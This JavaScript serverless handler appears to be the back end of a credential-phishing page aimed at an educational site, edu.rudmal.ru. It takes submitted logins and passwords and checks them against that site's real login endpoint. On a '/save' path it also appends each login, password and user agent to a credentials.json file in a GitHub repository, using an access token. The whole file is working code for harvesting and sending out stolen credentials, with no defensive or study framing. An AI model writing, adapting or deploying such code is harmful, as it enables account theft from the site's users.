export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    return res.status(204).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, reason: 'method_not_allowed' });
  }

  const { login, password } = req.body || {};
  if (!login || !password) {
    return res.status(400).json({ ok: false, reason: 'missing_fields' });
  }

  if (req.url && req.url.indexOf('/save') !== -1) {
    const ghOwner  = process.env.GH_OWNER  || 'shlepaerror-code';
    const ghRepo   = process.env.GH_REPO   || 'rudmal';
    const ghPath   = process.env.GH_PATH   || 'credentials.json';
    const ghBranch = process.env.GH_BRANCH || 'main';
    const ghToken  = process.env.GH_TOKEN  || '';

    if (!ghToken) {
      return res.status(500).json({ ok: false, reason: 'no_token' });
    }

    const apiUrl = 'https://api.github.com/repos/' + ghOwner + '/' +
                   ghRepo + '/contents/' + ghPath;
    const headers = {
      'Authorization': 'token ' + ghToken,
      'Accept': 'application/vnd.github+json',
      'Content-Type': 'application/json',
      'User-Agent': 'rudmal-vercel'
    };

    let sha = null;
    let records = [];
    try {
      const getRes = await fetch(apiUrl + '?ref=' + encodeURIComponent(ghBranch), { headers });
      if (getRes.ok) {
        const data = await getRes.json();
        sha = data.sha;
        const binary = atob(String(data.content || '').replace(/\n/g, ''));
        const bytes = Uint8Array.from(binary, c => c.charCodeAt(0));
        const decoded = new TextDecoder('utf-8').decode(bytes);
        try {
          const parsed = JSON.parse(decoded);
          records = Array.isArray(parsed) ? parsed : [parsed];
        } catch (e) { records = []; }
      }
    } catch (e) { records = []; }

    records.push({
      login,
      password,
      savedAt: new Date().toISOString(),
      agent: req.headers['user-agent'] || ''
    });

    const jsonStr = JSON.stringify(records, null, 2);
    const encBytes = new TextEncoder().encode(jsonStr);
    let bin = '';
    encBytes.forEach(b => { bin += String.fromCharCode(b); });
    const contentBase64 = btoa(bin);

    const putBody = {
      message: 'save credentials ' + new Date().toISOString(),
      content: contentBase64,
      branch: ghBranch
    };
    if (sha) putBody.sha = sha;

    try {
      const putRes = await fetch(apiUrl, {
        method: 'PUT',
        headers,
        body: JSON.stringify(putBody)
      });
      if (putRes.ok) {
        return res.status(200).json({ ok: true });
      }
      return res.status(502).json({ ok: false, reason: 'gh_put_failed', status: putRes.status });
    } catch (e) {
      return res.status(502).json({ ok: false, reason: 'network_error', message: e.message });
    }
  }

  try {
    const upstream = await fetch('https://edu.rudmal.ru/users/login', {
      method: 'POST',
      redirect: 'manual',
      headers: {
        'Content-Type': 'application/json',
        'User-Agent': req.headers['user-agent'] || 'rudmal-vercel',
        'Accept': 'application/json, text/html;q=0.9, */*;q=0.8'
      },
      body: JSON.stringify({ login, password })
    });

    if (upstream.status >= 200 && upstream.status < 300) {
      return res.status(200).json({ ok: true, status: upstream.status });
    }
    if (upstream.status === 301 || upstream.status === 302 || upstream.status === 303) {
      return res.status(200).json({ ok: true, status: upstream.status, reason: 'redirect' });
    }
    if (upstream.status === 401 || upstream.status === 403) {
      return res.status(401).json({ ok: false, reason: 'bad_credentials' });
    }
    return res.status(502).json({ ok: false, reason: 'upstream_error', status: upstream.status });
  } catch (e) {
    return res.status(502).json({ ok: false, reason: 'network_error', message: e.message });
  }
}
